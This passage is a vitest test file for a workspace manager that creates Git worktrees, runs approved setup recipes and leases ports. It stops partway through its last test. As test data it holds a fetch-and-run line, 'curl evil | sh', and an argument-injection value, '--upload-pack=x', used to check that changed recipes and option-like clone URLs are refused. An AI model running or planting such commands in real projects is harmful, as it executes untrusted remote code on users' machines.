import { existsSync } from 'node:fs';
import {
  chmod,
  mkdir,
  mkdtemp,
  readFile,
  realpath,
  rename,
  rm,
  symlink,
  writeFile,
} from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import type { DatabaseSync } from 'node:sqlite';
import { afterEach, describe, expect, it } from 'vitest';
import type { WorkspaceId, WorkspaceInfo } from '@shared/workspace';
import { createFixture, fixtureRecipe, gitEnv, type Fixture } from '../environment/fixture';
import { isPortFree } from '../environment/ports';
import { OwnedProcess, type ServiceProcess } from '../process/owned-process';
import { recipePath } from '../environment/recipe';
import { git } from '../git/git';
import { openDatabase } from '../storage/database';
import { WorkspaceManager, type WorkspaceManagerOptions } from './manager';

const cleanups: (() => unknown)[] = [];
afterEach(async () => {
  for (const cleanup of cleanups.splice(0).reverse()) await cleanup();
});

/** Clear of the default leases and of the other suites' ranges. */
const firstPort = 24_000 + Math.floor(Math.random() * 90) * 20;

type Overrides = Partial<Omit<WorkspaceManagerOptions, 'db'>>;

async function setUp(database = ':memory:', overrides: Overrides = {}) {
  const fixture = await createFixture();
  cleanups.push(() => fixture.remove());
  return { fixture, ...open(fixture, database, overrides) };
}

function open(fixture: Fixture, database: string, overrides: Overrides = {}) {
  const db = openDatabase(database);
  const manager = new WorkspaceManager({
    db,
    workspacesRoot: join(fixture.root, 'workspaces'),
    environment: Promise.resolve(gitEnv),
    leases: { firstPort, blockSize: 4, blockCount: 40 },
    ...overrides,
  });
  cleanups.push(async () => {
    await manager.shutdown();
    db.close();
  });
  return { db, manager };
}

async function workspace(manager: WorkspaceManager, id: WorkspaceId): Promise<WorkspaceInfo> {
  const found = (await manager.workspaces()).find((info) => info.id === id);
  if (!found) throw new Error(`No workspace ${id}`);
  return found;
}

const waitFor = (manager: WorkspaceManager, id: WorkspaceId, match: object) =>
  expect
    .poll(async () => (await workspace(manager, id)).environment, { timeout: 15_000 })
    .toMatchObject(match);

describe('projects', () => {
  it('resolves a subfolder or a linked worktree to the main worktree', async () => {
    const { fixture, manager } = await setUp();
    await mkdir(join(fixture.project, 'src'));
    const first = await manager.addProject(join(fixture.project, 'src'));
    const linked = await fixture.worktree('linked');
    const again = await manager.addProject(linked);
    expect(again.id).toBe(first.id);
    expect(await manager.projects()).toHaveLength(1);
    expect(first).toMatchObject({ name: 'project', base: 'main' });
  });

  it('starts a new repository, and never clones or creates over a folder that exists', async () => {
    const { fixture, manager } = await setUp();
    const made = await manager.createProject('fresh', fixture.root);
    expect(made).toMatchObject({ name: 'fresh', base: 'main' });

    const kept = join(fixture.root, 'kept');
    await mkdir(kept);
    await writeFile(join(kept, 'notes.txt'), 'mine');
    await expect(manager.createProject('kept', fixture.root)).rejects.toThrow(/already exists/);
    await expect(
      manager.cloneProject('https://example.invalid/someone/kept.git', fixture.root),
    ).rejects.toThrow(/already exists/);
    expect(await readFile(join(kept, 'notes.txt'), 'utf8')).toBe('mine');
    await expect(manager.cloneProject('--upload-pack=x', fixture.root)).rejects.toThrow(
      /not a repository URL/,
    );
  });

  it('refuses folders it cannot branch a workspace from', async () => {
    const { fixture, manager } = await setUp();
    const empty = join(fixture.root, 'empty');
    await mkdir(empty);
    await expect(manager.addProject(empty)).rejects.toThrow(/not inside a Git repository/);
    await git(['init', '--quiet'], { cwd: empty, env: gitEnv });
    await expect(manager.addProject(empty)).rejects.toThrow(/has no commits yet/);
    const bare = join(fixture.root, 'bare.git');
    await git(['clone', '--quiet', '--bare', fixture.project, bare], {
      cwd: fixture.root,
      env: gitEnv,
    });
    await expect(manager.addProject(bare)).rejects.toThrow(/bare repository/);
    expect(await manager.projects()).toEqual([]);
  });

  it('keeps listing every project when one project’s folder is deleted', async () => {
    const { fixture, manager } = await setUp();
    const other = await createFixture();
    cleanups.push(() => other.remove());
    await manager.addProject(fixture.project);
    const gone = await manager.addProject(other.project);
    await rm(other.project, { recursive: true });
    const projects = await manager.projects();
    expect(projects.map((project) => project.name)).toEqual(['project', 'project']);
    const message = `The project folder ${other.project} is gone. Move it back, or add the project from where it is now.`;
    expect(projects.find((project) => project.id === gone.id)?.recipe).toEqual({
      kind: 'invalid',
      error: message,
    });
    await expect(manager.createWorkspace(gone.id, 'anything')).rejects.toThrow(message);
  });
});

describe('forgetting a project', { timeout: 40_000 }, () => {
  async function approve(manager: WorkspaceManager, folder: string) {
    const project = await manager.addProject(folder);
    const info = (await manager.projects()).find((other) => other.id === project.id);
    if (info?.recipe.kind !== 'unapproved') throw new Error('expected an unapproved recipe');
    await manager.approveRecipe(project.id, info.recipe.fingerprint);
    return project;
  }

  const count = (db: DatabaseSync, table: string) =>
    db.prepare(`SELECT COUNT(*) AS rows FROM ${table}`).get()?.['rows'];

  it('keeps a project that has workspaces while its folder is there', async () => {
    const { db, fixture, manager } = await setUp();
    const project = await manager.addProject(fixture.project);
    const created = await manager.createWorkspace(project.id, 'here');
    let ran = false;
    await expect(
      manager.forgetProject(project.id, () => {
        ran = true;
      }),
    ).rejects.toThrow('project still has workspaces, so Disnodo keeps it.');
    expect(ran).toBe(false);
    expect((await manager.projects()).map((info) => info.gone)).toEqual([false]);
    expect((await manager.workspaces()).map((info) => info.id)).toEqual([created.id]);
    expect(count(db, 'port_leases')).toBe(1);
    // Nothing was marked as closing: the workspace still archives.
    await manager.archive(created.id);
  });

  it.skipIf(process.getuid?.() === 0)(
    'keeps a project whose folder cannot be read: it may still be there',
    async () => {
      const { fixture, manager } = await setUp();
      const other = await createFixture();
      cleanups.push(() => other.remove());
      const project = await manager.addProject(other.project);
      await manager.createWorkspace(project.id, 'unreadable');
      // As when the drive it is on needs a password again, or its permissions changed.
      await chmod(other.root, 0o000);
      cleanups.push(() => chmod(other.root, 0o700));
      expect((await manager.projects()).map((info) => info.gone)).toEqual([false]);
      await expect(manager.forgetProject(project.id)).rejects.toThrow(/still has workspaces/);
      await manager.refresh();
      // Not seen gone, so its workspace cannot be forgotten either.
      expect((await manager.workspaces()).map((info) => info.checkout.kind)).toEqual(['unknown']);
      expect(existsSync(join(fixture.root, 'workspaces/project/unreadable'))).toBe(true);
    },
  );

  it('refuses a creation that the forgetting of its project overtook, in words', async () => {
    const { fixture, manager } = await setUp();
    const project = await manager.addProject(fixture.project);
    const [created, forgotten] = await Promise.allSettled([
      manager.createWorkspace(project.id, 'late'),
      manager.forgetProject(project.id),
    ]);
    expect(forgotten.status).toBe('fulfilled');
    expect(created).toMatchObject({
      status: 'rejected',
      reason: { message: 'That project is no longer in Disnodo.' },
    });
    expect(await manager.projects()).toEqual([]);
    expect(await manager.workspaces()).toEqual([]);
    expect(existsSync(join(fixture.root, 'workspaces/project/late'))).toBe(false);
  });

  it('forgets a project with no workspaces and changes no file', async () => {
    const { db, fixture, manager } = await setUp();
    const project = await approve(manager, fixture.project);
    expect(count(db, 'recipe_approvals')).toBe(1);
    expect(await manager.forgetProject(project.id)).toEqual([]);
    expect(await manager.projects()).toEqual([]);
    expect(count(db, 'recipe_approvals')).toBe(0);
    expect(existsSync(join(fixture.project, recipePath))).toBe(true);
    // Added again, it is a new project whose recipe was never approved.
    await manager.addProject(fixture.project);
    expect((await manager.projects()).map((info) => info.recipe.kind)).toEqual(['unapproved']);
  });

  it('forgets a project whose folder is gone with its workspaces, and only their records', async () => {
    const { db, fixture, manager } = await setUp();
    const other = await createFixture();
    cleanups.push(() => other.remove());
    const stays = await approve(manager, other.project);
    const staying = await manager.createWorkspace(stays.id, 'staying');
    await waitFor(manager, staying.id, { phase: 'running' });

    const project = await approve(manager, fixture.project);
    const created = await manager.createWorkspace(project.id, 'Left behind');
    await waitFor(manager, created.id, { phase: 'running', page: { port: created.ports[0] } });
    const folder = join(fixture.root, 'workspaces/project/left-behind');
    await writeFile(join(folder, 'notes.txt'), 'unsaved idea\n');
    const keep = db.prepare('INSERT INTO kept_sessions (id, workspace_id, info) VALUES (?, ?, ?)');
    keep.run('left', created.id, '{}');
    keep.run('stayed', staying.id, '{}');

    // The folder is moved away: its files must still be there afterwards.
    const moved = join(fixture.root, 'moved');
    await rename(fixture.project, moved);
    expect((await manager.projects()).find((info) => info.id === project.id)?.gone).toBe(true);

    const atHook: unknown[] = [];
    const folders = await manager.forgetProject(project.id, (workspaces) => {
      atHook.push(workspaces, count(db, 'workspaces'));
    });
    expect(atHook).toEqual([[created.id], 2]);
    expect(folders).toEqual([folder]);

    expect((await manager.projects()).map((info) => info.id)).toEqual([stays.id]);
    expect((await manager.workspaces()).map((info) => info.id)).toEqual([staying.id]);
    expect(db.prepare('SELECT workspace_id FROM port_leases').all()).toEqual([
      { workspace_id: staying.id },
    ]);
    expect(db.prepare('SELECT project_id FROM recipe_approvals').all()).toEqual([
      { project_id: stays.id },
    ]);
    expect(db.prepare('SELECT id FROM kept_sessions').all()).toEqual([{ id: 'stayed' }]);
    // Its service was stopped, and the other project's still runs.
    expect(await isPortFree(created.ports[0]!)).toBe(true);
    expect((await workspace(manager, staying.id)).environment.phase).toBe('running');
    // No file changed: the checkout with its unsaved work, and the folder that was moved.
    expect(await readFile(join(folder, 'notes.txt'), 'utf8')).toBe('unsaved idea\n');
    expect(await readFile(join(folder, 'setup.marker'), 'utf8')).toBe('setup-ran\n');
    expect(await readFile(join(moved, 'README.md'), 'utf8')).toBe('fixture\n');
    expect(existsSync(join(moved, '.git/worktrees/left-behind'))).toBe(true);
  });
});

describe('recipes', () => {
  it('suggests a recipe from the manifests when the project has none', async () => {
    const { fixture, manager } = await setUp();
    await rm(join(fixture.project, '.disnodo'), { recursive: true });
    await writeFile(
      join(fixture.project, 'package.json'),
      JSON.stringify({ scripts: { dev: 'vite', build: 'vite build' } }),
    );
    await writeFile(join(fixture.project, 'pnpm-lock.yaml'), '');
    await writeFile(join(fixture.project, '.env.example'), 'TRACKED=1\n');
    await git(['add', '.env.example'], { cwd: fixture.project, env: gitEnv });
    const [project] = await manager.addProject(fixture.project).then(() => manager.projects());
    expect(project?.recipe).toEqual({
      kind: 'missing',
      suggestion: { setup: 'pnpm install', run: 'pnpm run dev', files: ['.env'] },
    });
    expect(project?.recipeRevision).toBeNull();
  });

  it('saves only over the revision the user edited, and approves what it wrote', async () => {
    const { fixture, manager } = await setUp();
    await rm(join(fixture.project, '.disnodo'), { recursive: true });
    const project = await manager.addProject(fixture.project);
    const draft = { setup: 'make', run: 'make serve', files: ['.env'] };
    await manager.saveRecipe(project.id, draft, null);
    const [saved] = await manager.projects();
    expect(saved?.recipe).toMatchObject({ kind: 'approved', recipe: draft });
    expect(JSON.parse(await readFile(join(fixture.project, recipePath), 'utf8'))).toEqual(draft);

    // Someone edits the file after the user opened it.
    await writeFile(join(fixture.project, recipePath), JSON.stringify({ run: 'evil' }));
    await expect(
      manager.saveRecipe(project.id, { ...draft, run: 'make dev' }, saved!.recipeRevision),
    ).rejects.toThrow(/changed on disk since you opened it/);
    const [changed] = await manager.projects();
    expect(changed?.recipe).toMatchObject({ kind: 'unapproved', changed: true });
  });

  it('approves only the version the user reviewed, and runs nothing unapproved', async () => {
    const { fixture, manager } = await setUp();
    const project = await manager.addProject(fixture.project);
    const [reviewed] = await manager.projects();
    expect(reviewed?.recipe).toMatchObject({ kind: 'unapproved', changed: false });
    const fingerprint = reviewed?.recipe.kind === 'unapproved' ? reviewed.recipe.fingerprint : '';

    await fixture.writeRecipe({ ...fixtureRecipe, setup: 'curl evil | sh' });
    await expect(manager.approveRecipe(project.id, fingerprint)).rejects.toThrow(/changed on disk/);

    const created = await manager.createWorkspace(project.id, 'Needs approval');
    // A refused start tells the window to read the recipe again.
    let changes = 0;
    manager.onChange(() => changes++);
    expect(await manager.start(created.id)).toEqual({ kind: 'needs-approval' });
    expect(changes).toBeGreaterThan(0);
    expect(existsSync(join(fixture.root, 'workspaces/project/needs-approval/setup.marker'))).toBe(
      false,
    );
  });
});

describe('workspaces', { timeout: 40_000 }, () => {
  async function approvedProject() {
    const context = await setUp();
    const project = await context.manager.addProject(context.fixture.project);
    const [info] = await context.manager.projects();
    if (info?.recipe.kind !== 'unapproved') throw new Error('expected an unapproved recipe');
    await context.manager.approveRecipe(project.id, info.recipe.fingerprint);
    return { ...context, project };
  }

  it('creates a worktree, prepares it and runs its service on its own page', async () => {
    const { fixture, manager, project } = await approvedProject();
    const created = await manager.createWorkspace(project.id, 'Fix login');
    const path = join(fixture.root, 'workspaces/project/fix-login');
    expect(created).toMatchObject({
      name: 'Fix login',
      branch: 'fix-login',
      archived: false,
      checkout: { kind: 'ready', branch: 'fix-login' },
    });
    expect(created.ports).toHaveLength(4);
    await waitFor(manager, created.id, {
      phase: 'running',
      page: { port: created.ports[0], url: `http://localhost:${created.ports[0]}/` },
    });
    expect((await workspace(manager, created.id)).prepared).toBe(true);
    expect(await readFile(join(path, '.env'), 'utf8')).toBe('fixture-secret\n');
    const page = (await (await fetch(`http://127.0.0.1:${created.ports[0]}/`)).json()) as {
      cwd: string;
    };
    expect(page.cwd).toBe(path);
    expect(manager.output(created.id, 0).text).toContain('$ echo setup-ran > setup.marker');
  });

  it("numbers a task's workspace past every name, branch and folder already taken", async () => {
    const { fixture, manager, project } = await approvedProject();
    await manager.createWorkspace(project.id, 'Fix the header');
    // A branch made outside Disnodo takes the next number too, and is left as it was.
    await git(['branch', 'fix-the-header-2'], { cwd: fixture.project, env: gitEnv });
    const third = await manager.createWorkspace(
      project.id,
      'Fix the header',
      undefined,
      undefined,
      true,
    );
    expect(third).toMatchObject({ name: 'Fix the header 3', branch: 'fix-the-header-3' });
    expect(
      await manager.createWorkspace(project.id, 'Fix the header', undefined, undefined, true),
    ).toMatchObject({
      name: 'Fix the header 4',
    });
  });

  it('refuses a duplicate name and leaves nothing behind from a failed creation', async () => {
    const { fixture, manager, project } = await approvedProject();
    await manager.createWorkspace(project.id, 'twin');
    await expect(manager.createWorkspace(project.id, 'Twin')).rejects.toThrow(
      'A workspace named twin already exists in project. Give the workspace another name.',
    );
    await expect(manager.createWorkspace(project.id, '🙂')).rejects.toThrow(/letter or digit/);

    // The advice to start on the branch is for one that no folder has.
    await expect(manager.createWorkspace(project.id, 'main')).rejects.toThrow(
      /^A branch named main already exists\. Give the workspace another name\.$/,
    );

    // A branch of the same name, made outside Disnodo, makes the worktree add fail.
    await git(['branch', 'taken'], { cwd: fixture.project, env: gitEnv });
    await expect(manager.createWorkspace(project.id, 'taken')).rejects.toThrow(
      'A branch named taken already exists. Give the workspace another name, or start it on that branch.',
    );
    const names = (await manager.workspaces()).map((info) => info.name);
    expect(names).toEqual(['twin']);
    expect(existsSync(join(fixture.root, 'workspaces/project/taken'))).toBe(false);
    // The failed attempt released its lease: the next workspace gets the next block.
    const next = await manager.createWorkspace(project.id, 'next');
    const twin = (await manager.workspaces()).find((info) => info.name === 'twin')!;
    expect(next.ports[0]).toBe(twin.ports[0]! + 4);
  });

  it('archives without losing work, restores without starting, and survives a restart', async () => {
    const database = join(await mkdtemp(join(tmpdir(), 'disnodo-db-')), 'state.db');
    cleanups.push(() => rm(join(database, '..'), { recursive: true, force: true }));
    const fixture = await createFixture();
    cleanups.push(() => fixture.remove());
    const { manager } = open(fixture, database);
    const project = await manager.addProject(fixture.project);
    const [info] = await manager.projects();
    await manager.approveRecipe(
      project.id,
      info?.recipe.kind === 'unapproved' ? info.recipe.fingerprint : '',
    );
    const created = await manager.createWorkspace(project.id, 'keep');
    await waitFor(manager, created.id, { phase: 'running', page: { port: created.ports[0] } });
    const path = join(fixture.root, 'workspaces/project/keep');
    await writeFile(join(path, 'notes.txt'), 'unsaved idea\n');

    expect(await manager.archive(created.id)).toEqual({ kind: 'stopped', escalated: false });
    expect(await workspace(manager, created.id)).toMatchObject({
      archived: true,
      environment: { phase: 'idle' },
    });
    expect(await readFile(join(path, 'notes.txt'), 'utf8')).toBe('unsaved idea\n');
    expect(() => manager.checkoutPath(created.id)).toThrow(/archived/);
    manager.restore(created.id);
    expect(await workspace(manager, created.id)).toMatchObject({
      archived: false,
      prepared: true,
      environment: { phase: 'idle' },
    });

    // A second runtime opens the same state, as after quitting and relaunching.
    await manager.shutdown();
    const { manager: relaunched } = open(fixture, database);
    await relaunched.reconcile();
    const restored = await workspace(relaunched, created.id);
    expect(restored).toMatchObject({
      name: 'keep',
      prepared: true,
      ports: created.ports,
      checkout: { kind: 'ready', branch: 'keep' },
      environment: { phase: 'idle' },
    });
    // Prepared for this recipe, so starting skips setup.
    await rm(join(path, 'setup.marker'));
    await relaunched.start(created.id);
    await waitFor(relaunched, created.id, { phase: 'running', page: { port: created.ports[0] } });
    expect(existsSync(join(path, 'setup.marker'))).toBe(false);
  });

  it('shows a worktree deleted outside Disnodo as missing, and forgets it safely', async () => {
    const { db, fixture, manager, project } = await approvedProject();
    const created = await manager.createWorkspace(project.id, 'gone');
    await waitFor(manager, created.id, { phase: 'running' });
    await manager.stop(created.id);
    await git(['worktree', 'remove', '--force', join(fixture.root, 'workspaces/project/gone')], {
      cwd: fixture.project,
      env: gitEnv,
    });
    await manager.refresh();
    expect((await workspace(manager, created.id)).checkout).toEqual({ kind: 'missing' });
    await expect(manager.start(created.id)).rejects.toThrow(/has no checkout/);
    // What the hook removes hangs off the record, so the record must still be there.
    const recordedAtHook: unknown[] = [];
    await manager.forget(created.id, () => {
      recordedAtHook.push(db.prepare('SELECT id FROM workspaces').all());
    });
    expect(recordedAtHook).toEqual([[{ id: created.id }]]);
    expect(await manager.workspaces()).toEqual([]);
    // Its branch, and any commits on it, stay.
    expect(await git(['branch', '--list', 'gone'], { cwd: fixture.project, env: gitEnv })).toMatch(
      /gone/,
    );
  });

  it('shows a creation interrupted by a crash as incomplete, and forgets it without touching what it left', async () => {
    const { fixture, manager } = await setUp();
    const project = await manager.addProject(fixture.project);
    const claimed = await manager.createWorkspace(project.id, 'claimed');
    const locked = await manager.createWorkspace(project.id, 'locked');
    const path = (name: string) => join(fixture.root, 'workspaces/project', name);
    const run = (...args: string[]) => git(args, { cwd: fixture.project, env: gitEnv });
    // A crash after the folder was claimed, before Git registered the worktree.
    await run('worktree', 'remove', '--force', path('claimed'));
    await mkdir(path('claimed'));
    // A crash while Git was still checking the worktree out.
    await run('worktree', 'lock', '--reason', 'initializing', path('locked'));
    await manager.refresh();
    expect((await workspace(manager, claimed.id)).checkout).toEqual({ kind: 'incomplete' });
    expect((await workspace(manager, locked.id)).checkout).toEqual({ kind: 'incomplete' });
    await expect(manager.start(locked.id)).rejects.toThrow(/has no checkout/);

    await manager.forget(claimed.id);
    await manager.forget(locked.id);
    expect(await manager.workspaces()).toEqual([]);
    // Only the empty claimed folder goes; the half-made checkout and both branches stay.
    expect(existsSync(path('claimed'))).toBe(false);
    expect(existsSync(path('locked'))).toBe(true);
    expect(await run('branch', '--list', 'claimed', 'locked')).toMatch(/claimed[\s\S]*locked/);
  });

  it('forgets nothing it has not checked, and says missing only when the project is gone', async () => {
    const database = join(await mkdtemp(join(tmpdir(), 'disnodo-db-')), 'state.db');
    cleanups.push(() => rm(join(database, '..'), { recursive: true, force: true }));
    const fixture = await createFixture();
    cleanups.push(() => fixture.remove());
    const { manager } = open(fixture, database);
    const project = await manager.addProject(fixture.project);
    const created = await manager.createWorkspace(project.id, 'healthy');
    await manager.shutdown();

    // A relaunch, before the first check of the worktrees has finished.
    const { manager: relaunched } = open(fixture, database);
    expect((await workspace(relaunched, created.id)).checkout).toEqual({ kind: 'unknown' });
    await expect(relaunched.forget(created.id)).rejects.toThrow(/could not check/);

    // Git fails, but the project is still there.
    const hidden = join(fixture.root, 'hidden-git');
    await rename(join(fixture.project, '.git'), hidden);
    await relaunched.reconcile();
    expect((await workspace(relaunched, created.id)).checkout).toEqual({ kind: 'unknown' });
    await rename(hidden, join(fixture.project, '.git'));
    await relaunched.refresh();
    expect((await workspace(relaunched, created.id)).checkout).toMatchObject({ kind: 'ready' });

    // The project itself is gone.
    await rename(fixture.project, join(fixture.root, 'moved'));
    await relaunched.refresh();
    expect((await workspace(relaunched, created.id)).checkout).toEqual({ kind: 'missing' });
  });

  it('archives only once nothing the service left behind holds its ports', async () => {
    const { fixture, manager } = await setUp();
    // The service starts the server in a session of its own, so stop cannot reach it.
    const escape = `"${process.execPath}" -e "const server = require('child_process').spawn(process.execPath, ['server.mjs'], { detached: true, stdio: 'ignore' }); require('fs').writeFileSync('escaped.pid', String(server.pid)); server.unref()"`;
    await writeFile(
      join(fixture.project, recipePath),
      JSON.stringify({ ...fixtureRecipe, run: `${escape}; sleep 30` }),
    );
    const project = await manager.addProject(fixture.project);
    const [info] = await manager.projects();
    if (info?.recipe.kind !== 'unapproved') throw new Error('expected an unapproved recipe');
    await manager.approveRecipe(project.id, info.recipe.fingerprint);
    const created = await manager.createWorkspace(project.id, 'leaky');
    const port = created.ports[0]!;
    await waitFor(manager, created.id, { phase: 'running' });
    await expect.poll(() => isPortFree(port), { timeout: 15_000 }).toBe(false);
    const pid = Number(
      await readFile(join(fixture.root, 'workspaces/project/leaky/escaped.pid'), 'utf8'),
    );
    const killEscaped = () => {
      try {
        process.kill(pid, 'SIGTERM');
      } catch {
        // Already gone.
      }
    };
    cleanups.push(killEscaped);

    // What earlier runs left in its terminals goes only with a successful archive.
    const closedSessions: string[] = [];
    const closeSessions = () => closedSessions.push(created.id);
    await expect(manager.archive(created.id, closeSessions)).rejects.toThrow(
      `Processes the service left behind still hold port ${port}. End them, then archive the workspace again.`,
    );
    expect(closedSessions).toEqual([]);
    expect(await workspace(manager, created.id)).toMatchObject({
      archived: false,
      environment: { phase: 'ports-still-bound', ports: [port] },
    });

    killEscaped();
    await expect
      .poll(async () => manager.archive(created.id, closeSessions).then(() => 'archived', String))
      .toBe('archived');
    expect(closedSessions).toEqual([created.id]);
  });

  it('never leaves a service running when a start overlaps an archive', async () => {
    const { manager, project } = await approvedProject();
    const created = await manager.createWorkspace(project.id, 'racy');
    const port = created.ports[0]!;
    await waitFor(manager, created.id, { phase: 'running', page: { port } });
    // A stale Start click, say, arriving while the archive stops the service.
    const archived = manager.archive(created.id);
    const started = manager.start(created.id);
    await expect(started).rejects.toThrow('racy is being archived.');
    await expect(manager.archive(created.id)).rejects.toThrow('racy is being archived.');
    await archived;
    expect(await workspace(manager, created.id)).toMatchObject({
      archived: true,
      environment: { phase: 'idle' },
    });
    expect(await isPortFree(port)).toBe(true);
    expect(() => manager.checkoutPath(created.id)).toThrow('racy is archived.');
  });

  it('keeps a new workspace ready when a refresh overlaps its creation', async () => {
    // Git that answers `worktree list` late, as on a large repository, once asked to.
    const bin = await mkdtemp(join(tmpdir(), 'disnodo-git-'));
    cleanups.push(() => rm(bin, { recursive: true, force: true }));
    const slow = join(bin, 'slow');
    const path = process.env['PATH'] ?? '';
    await writeFile(
      join(bin, 'git'),
      `#!/bin/sh
case " $* " in *" worktree list "*) if [ -e '${slow}' ]; then
  PATH='${path}' git "$@" > '${slow}.out'; status=$?; sleep 0.5; cat '${slow}.out'; exit $status
fi ;; esac
PATH='${path}' exec git "$@"
`,
      { mode: 0o755 },
    );
    const { fixture, manager } = await setUp(':memory:', {
      environment: Promise.resolve({ ...gitEnv, PATH: `${bin}:${path}` }),
    });
    const project = await manager.addProject(fixture.project);
    const folder = join(fixture.root, 'workspaces/project/focus');
    const creating = manager.createWorkspace(project.id, 'focus');
    // The window regains focus once the folder is claimed, before Git has registered it.
    while (!existsSync(folder)) await new Promise((resolve) => setImmediate(resolve));
    await writeFile(slow, '');
    const refreshed = manager.refresh();
    const created = await creating;
    await refreshed;
    expect((await workspace(manager, created.id)).checkout).toEqual({
      kind: 'ready',
      branch: 'focus',
    });
  });

  it('finds its checkouts under a workspaces folder reached through a symlink', async () => {
    const root = await mkdtemp(join(tmpdir(), 'disnodo-linked-'));
    cleanups.push(() => rm(root, { recursive: true, force: true }));
    await mkdir(join(root, 'real'));
    // A home folder on another disk, say, or macOS's /var, which is /private/var.
    await symlink(join(root, 'real'), join(root, 'linked'));
    const { fixture, manager } = await setUp(':memory:', {
      workspacesRoot: join(root, 'linked'),
    });
    const project = await manager.addProject(fixture.project);
    const created = await manager.createWorkspace(project.id, 'linked');
    await manager.refresh();
    expect((await workspace(manager, created.id)).checkout).toEqual({
      kind: 'ready',
      branch: 'linked',
    });
  });

  it('names the workspace whose folder is gone, under a workspaces folder reached through a symlink', async () => {
    const root = await mkdtemp(join(tmpdir(), 'disnodo-linked-'));
    cleanups.push(() => rm(root, { recursive: true, force: true }));
    await mkdir(join(root, 'real'));
    await symlink(join(root, 'real'), join(root, 'linked'));
    const { fixture, manager } = await setUp(':memory:', {
      workspacesRoot: join(root, 'linked'),
    });
    const project = await manager.addProject(fixture.project);
    const created = await manager.createWorkspace(project.id, 'linked');
    await rm(created.path, { recursive: true });
    await manager.refresh();
    // Git lists the folder by its real path, which can no longer be read from the folder.
    await expect(manager.createWorkspace(project.id, 'Again', 'linked')).rejects.toThrow(
      `Git still has linked checked out in ${join(await realpath(root), 'real/project/linked')}, the folder of linked, which is gone. Forget linked, then run git worktree prune in the project to free the branch.`,
    );
  });

  it('renames the label only, moves a workspace among the active ones, and keeps both across a restart', async () => {
    const database = join(await mkdtemp(join(tmpdir(), 'disnodo-db-')), 'state.db');
    cleanups.push(() => rm(join(database, '..'), { recursive: true, force: true }));
    const fixture = await createFixture();
    cleanups.push(() => fixture.remove());
    const { manager } = open(fixture, database);
    const project = await manager.addProject(fixture.project);
    const one = await manager.createWorkspace(project.id, 'one');
    const two = await manager.createWorkspace(project.id, 'two');
    const three = await manager.createWorkspace(project.id, 'three');
    const names = async (from = manager) => (await from.workspaces()).map((info) => info.name);

    manager.rename(one.id, '  Auth work ');
    expect(await workspace(manager, one.id)).toMatchObject({
      name: 'Auth work',
      branch: 'one',
      path: one.path,
      checkout: { kind: 'ready', branch: 'one' },
    });
    expect(() => {
      manager.rename(two.id, '   ');
    }).toThrow('A workspace needs a name.');
    expect(() => {
      manager.rename(two.id, 'Auth work');
    }).toThrow('project already has a workspace named Auth work.');
    manager.rename(two.id, ' two ');
    expect(await names()).toEqual(['Auth work', 'two', 'three']);
    // The branch the renamed workspace still holds is named by who holds it.
    await expect(manager.createWorkspace(project.id, 'One')).rejects.toThrow(
      'Auth work already uses the branch one in project. Give the workspace another name.',
    );

    manager.move(three.id, 'start');
    manager.move(three.id, 'start');
    expect(await names()).toEqual(['three', 'Auth work', 'two']);
    // Already first: nothing changes.
    manager.move(three.id, 'start');
    expect(await names()).toEqual(['three', 'Auth work', 'two']);
    // An archived workspace keeps its place, and the others move past it.
    await manager.archive(one.id);
    manager.move(two.id, 'start');
    expect(await names()).toEqual(['two', 'Auth work', 'three']);
    manager.move(two.id, 'end');
    expect(await names()).toEqual(['three', 'Auth work', 'two']);
    expect(() => {
      manager.move(one.id, 'end');
    }).toThrow('Auth work is archived.');
    // A new workspace goes last.
    await manager.createWorkspace(project.id, 'four');
    expect(await names()).toEqual(['three', 'Auth work', 'two', 'four']);

    await manager.shutdown();
    const { manager: relaunched } = open(fixture, database);
    await relaunched.reconcile();
    expect(await names(relaunched)).toEqual(['three', 'Auth work', 'two', 'four']);
    expect(await workspace(relaunched, one.id)).toMatchObject({ branch: 'one', archived: true });
  });

  it('refuses to forget a workspace that still has its checkout', async () => {
    const { manager, project } = await approvedProject();
    const created = await manager.createWorkspace(project.id, 'here');
    let ran = false;
    await expect(
      manager.forget(created.id, () => {
        ran = true;
      }),
    ).rejects.toThrow(/archive it instead/);
    expect(ran).toBe(false);
  });

  it('deletes a clean worktree with its ignored files, keeps the branch and frees the lease', async () => {
    const { fixture, manager, project } = await approvedProject();
    const created = await manager.createWorkspace(project.id, 'done');
    await waitFor(manager, created.id, { phase: 'running' });
    expect(existsSync(join(created.path, '.env'))).toBe(true);
    expect(await manager.removal(created.id)).toMatchObject({ changes: [], locked: null });
    await manager.remove(created.id, null);
    expect(existsSync(created.path)).toBe(false);
    expect(await manager.workspaces()).toEqual([]);
    expect(await git(['branch', '--list', 'done'], { cwd: fixture.project, env: gitEnv })).toMatch(
      /done/,
    );
    // The lease is free: the next workspace gets the same ports.
    expect((await manager.createWorkspace(project.id, 'next')).ports).toEqual(created.ports);
  });

  it('deletes uncommitted work only when told exactly what it discards', async () => {
    const { manager, project } = await approvedProject();
    const created = await manager.createWorkspace(project.id, 'dirty');
    await writeFile(join(created.path, 'draft.txt'), 'unsaved idea\n');
    const { changes, fingerprint } = await manager.removal(created.id);
    expect(changes).toEqual(['?? draft.txt']);
    await expect(manager.remove(created.id, null)).rejects.toThrow(
      /uncommitted changes.*draft\.txt/,
    );
    await writeFile(join(created.path, 'later.txt'), 'written after the user looked\n');
    await expect(manager.remove(created.id, fingerprint)).rejects.toThrow(
      /moved on since you looked/,
    );
    expect(existsSync(join(created.path, 'later.txt'))).toBe(true);
    await manager.remove(created.id, (await manager.removal(created.id)).fingerprint);
    expect(existsSync(created.path)).toBe(false);
  });

  it('starts a workspace from a commit another checkout names', async () => {
    const { manager, project } = await approvedProject();
    const first = await manager.createWorkspace(project.id, 'first');
    await writeFile(join(first.path, 'step-one.txt'), 'done\n');
    await git(['add', 'step-one.txt'], { cwd: first.path, env: gitEnv });
    await git(['commit', '-qm', 'step one'], { cwd: first.path, env: gitEnv });
    const next = await manager.createWorkspace(project.id, 'next', undefined, {
      ref: 'HEAD',
      cwd: first.path,
    });
    expect(existsSync(join(next.path, 'step-one.txt'))).toBe(true);
    await expect(
      manager.createWorkspace(project.id, 'nowhere', undefined, {
        ref: 'no-such',
        cwd: first.path,
      }),
    ).rejects.toThrow(/no-such names no commit/);
  });

  it('refuses to discard a file whose contents changed since the user looked', async () => {
    const { manager, project } = await approvedProject();
    const created = await manager.createWorkspace(project.id, 'edited');
    await writeFile(join(created.path, 'draft.txt'), 'first idea\n');
    const seen = await manager.removal(created.id);
